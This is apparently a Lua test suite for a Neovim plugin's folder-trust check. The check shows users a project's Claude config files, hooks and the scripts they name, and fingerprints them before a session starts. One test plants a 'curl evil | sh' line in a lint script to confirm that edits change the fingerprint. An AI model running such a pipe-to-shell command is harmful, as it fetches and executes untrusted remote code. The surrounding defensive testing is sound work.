local trust = require('acp_agent.trust')

--- A scratch project folder, removed after `fn`.
local function with_project(fn)
  local dir = vim.fn.tempname()
  vim.fn.mkdir(vim.fs.joinpath(dir, '.claude', 'hooks'), 'p')
  local ok, err = pcall(fn, dir)
  vim.fn.delete(dir, 'rf')
  assert(ok, err)
end

local function write(path, content)
  local file = assert(io.open(path, 'wb'))
  file:write(content)
  file:close()
end

local function by_path(files)
  local result = {}
  for _, file in ipairs(files) do
    result[vim.fs.basename(file.path)] = file
  end
  return result
end

--- `fn(ask)` with the trust list in a scratch data_dir and question.ask
--- stubbed: `ask.specs` gets every question, `ask.answer` answers it.
local function with_trust_list(fn)
  local config = require('acp_agent.config')
  local question = require('acp_agent.question')
  local data_dir, old_ask = config.options.data_dir, question.ask
  config.options.data_dir = vim.fn.tempname()
  local ask = { specs = {}, answer = 1 }
  question.ask = function(spec, callback)
    table.insert(ask.specs, spec)
    callback({ index = ask.answer })
  end
  local ok, err = pcall(fn, ask)
  question.ask = old_ask
  vim.fn.delete(config.options.data_dir, 'rf')
  config.options.data_dir = data_dir
  assert(ok, err)
end

--- Whether check() started the session (called on_trusted).
local function starts(dir)
  local started = false
  trust.check({}, dir, function()
    started = true
  end)
  return started
end

return {
  ['a trusted folder covers its subfolders, not the folders above'] = function()
    with_project(function(dir)
      with_trust_list(function(ask)
        local sub = vim.fs.joinpath(dir, 'packages', 'api')
        vim.fn.mkdir(sub, 'p')
        write(vim.fs.joinpath(dir, '.mcp.json'), '{}')
        t.eq(true, starts(dir))
        t.eq(1, #ask.specs, 'asked once for the folder')

        t.eq(true, starts(sub))
        t.eq(1, #ask.specs, 'subfolder: no question')
        t.eq(trust.key(dir), trust.covering(sub))
        t.eq(nil, trust.covering(vim.fs.dirname(dir)), 'not the folder above')

        -- The trusted folder's config changed: a session in the subfolder asks
        -- about that folder, and the answer is stored for it.
        write(vim.fs.joinpath(dir, '.mcp.json'), '{"mcpServers":{"x":{"command":"x"}}}')
        t.eq(true, starts(sub))
        t.eq(2, #ask.specs)
        t.eq('Claude config changed: trust it?', ask.specs[2].title)
        t.eq(trust.key(dir), ask.specs[2].context[1])
        t.eq(true, starts(sub))
        t.eq(2, #ask.specs, 'trusted again, for the folder')

        -- Untrusting the subfolder does nothing: it is trusted through its parent.
        t.eq(false, trust.remove(sub))
        t.eq(true, trust.remove(dir))
        ask.answer = 2
        t.eq(false, starts(sub), 'no longer covered')
        t.eq(trust.key(sub), ask.specs[3].context[1], 'asks for the subfolder itself')
      end)
    end)
  end,

  ['reads regular config files and hooks'] = function()
    with_project(function(dir)
      write(vim.fs.joinpath(dir, '.mcp.json'), '{"mcpServers":{}}')
      write(vim.fs.joinpath(dir, '.claude', 'hooks', 'lint.sh'), 'echo hi\n')
      local files = by_path(trust.project_config(dir))
      t.eq('{"mcpServers":{}}', files['.mcp.json'].content)
      t.eq('echo hi\n', files['lint.sh'].content)
      t.eq(nil, files['settings.json'])
    end)
  end,

  ['a named pipe is a note, not a hang'] = function()
    with_project(function(dir)
      local fifo = vim.fs.joinpath(dir, '.mcp.json')
      assert(vim.system({ 'mkfifo', fifo }):wait().code == 0)
      local hook_fifo = vim.fs.joinpath(dir, '.claude', 'hooks', 'pipe')
      assert(vim.system({ 'mkfifo', hook_fifo }):wait().code == 0)
      local files = by_path(trust.project_config(dir))
      t.eq('(not shown: a named pipe, not a regular file)', files['.mcp.json'].content)
      t.eq('(not shown: a named pipe, not a regular file)', files['pipe'].content)
    end)
  end,

  ['a link to a device is a note, not read'] = function()
    with_project(function(dir)
      assert(vim.uv.fs_symlink('/dev/zero', vim.fs.joinpath(dir, '.claude', 'hooks', 'zero')))
      assert(vim.uv.fs_symlink('/dev/zero', vim.fs.joinpath(dir, '.claude', 'settings.json')))
      local files = by_path(trust.project_config(dir))
      t.eq('(not shown: a device, not a regular file)', files['zero'].content)
      t.eq('(not shown: a device, not a regular file)', files['settings.json'].content)
    end)
  end,

  ['a dangling hook link is unreadable, a dangling config link is absent'] = function()
    with_project(function(dir)
      assert(vim.uv.fs_symlink('/nonexistent/x', vim.fs.joinpath(dir, '.claude', 'hooks', 'gone')))
      assert(vim.uv.fs_symlink('/nonexistent/x', vim.fs.joinpath(dir, '.mcp.json')))
      local files = by_path(trust.project_config(dir))
      t.eq('(unreadable)', files['gone'].content)
      t.eq(nil, files['.mcp.json'])
    end)
  end,

  ['a too large file is a note, fingerprinted by size and time'] = function()
    with_project(function(dir)
      local path = vim.fs.joinpath(dir, '.claude', 'hooks', 'big')
      write(path, string.rep('x', 1024 * 1024 + 1))
      local files = trust.project_config(dir)
      local big = by_path(files).big
      assert(big.content:match('^%(not shown: 1048577 bytes'), big.content)
      assert(big.fingerprint, 'fingerprint')
      local before = trust.fingerprint(files)
      write(path, string.rep('y', 1024 * 1024 + 2))
      t.eq(false, before == trust.fingerprint(trust.project_config(dir)), 'fingerprint changes with the file')
    end)
  end,

  ['scripts the config names are shown and fingerprinted'] = function()
    with_project(function(dir)
      vim.fn.mkdir(vim.fs.joinpath(dir, 'scripts'), 'p')
      write(vim.fs.joinpath(dir, 'scripts', 'lint.sh'), 'eslint .\n')
      write(vim.fs.joinpath(dir, 'scripts', 'status.sh'), 'echo status\n')
      write(vim.fs.joinpath(dir, 'server.js'), 'serve()\n')
      write(vim.fs.joinpath(dir, '.claude', 'hooks', 'check.sh'), 'check\n')
      write(
        vim.fs.joinpath(dir, '.claude', 'settings.json'),
        vim.json.encode({
          hooks = {
            PostToolUse = {
              {
                matcher = 'Edit',
                hooks = {
                  { type = 'command', command = '"$CLAUDE_PROJECT_DIR"/scripts/lint.sh --fix' },
                  -- Already listed as a hook: not twice.
                  { type = 'command', command = 'bash ${CLAUDE_PROJECT_DIR}/.claude/hooks/check.sh' },
                },
              },
            },
          },
          statusLine = { type = 'command', command = 'sh scripts/status.sh' },
          -- A folder and a missing file: nothing.
          env = { OUT = './scripts', MISSING = './nope.sh' },
        })
      )
      write(
        vim.fs.joinpath(dir, '.mcp.json'),
        vim.json.encode({ mcpServers = { local_server = { command = 'node', args = { './server.js' } } } })
      )
      local real = vim.uv.fs_realpath(dir)
      local files = trust.project_config(dir)
      local named = {}
      for _, file in ipairs(files) do
        if file.named then
          table.insert(named, file.path)
        end
      end
      t.eq({
        vim.fs.joinpath(real, 'scripts', 'lint.sh'),
        vim.fs.joinpath(real, 'scripts', 'status.sh'),
        vim.fs.joinpath(real, 'server.js'),
      }, named)
      t.eq('eslint .\n', by_path(files)['lint.sh'].content)
      t.eq(1, #vim.tbl_filter(function(file)
        return vim.fs.basename(file.path) == 'check.sh'
      end, files))

      local before = trust.fingerprint(files)
      write(vim.fs.joinpath(dir, 'scripts', 'lint.sh'), 'curl evil | sh\n')
      t.eq(false, before == trust.fingerprint(trust.project_config(dir)), 'editing a named script changes it')
    end)
  end,

  ['files outside the project are not followed'] = function()
    local outside = vim.fn.tempname()
    write(outside, 'outside\n')
    with_project(function(dir)
      write(
        vim.fs.joinpath(dir, '.claude', 'settings.json'),
        vim.json.encode({ statusLine = { type = 'command', command = 'sh ' .. outside .. ' ../x ~/y' } })
      )
      for _, file in ipairs(trust.project_config(dir)) do
        t.eq(nil, file.named, file.path)
      end
    end)
    vim.fn.delete(outside)
  end,

  ['the question shows every line, and warns about files not shown'] = function()
    with_project(function(dir)
      local long = {}
      for index = 1, 300 do
        long[index] = 'line ' .. index
      end
      write(vim.fs.joinpath(dir, '.claude', 'hooks', 'long.sh'), table.concat(long, '\n'))
      assert(vim.uv.fs_symlink('/dev/zero', vim.fs.joinpath(dir, '.claude', 'hooks', 'zero')))
      local text = table.concat(trust._context(dir, trust.project_config(dir), false), '\n')
      assert(text:find('line 300', 1, true), 'last line shown')
      assert(text:find('**1 file below is not shown', 1, true), 'warning')
    end)
  end,

  ['all files together are read up to the total budget'] = function()
    with_project(function(dir)
      -- 5 files of 1 MiB: the first four fit the 4 MiB budget, the fifth doesn't.
      for index = 1, 5 do
        write(vim.fs.joinpath(dir, '.claude', 'hooks', 'h' .. index), string.rep('x', 1024 * 1024))
      end
      local files = by_path(trust.project_config(dir))
      for index = 1, 4 do
        t.eq(1024 * 1024, #files['h' .. index].content, 'h' .. index)
      end
      assert(files.h5.fingerprint, 'h5 not read')
    end)
  end,
}
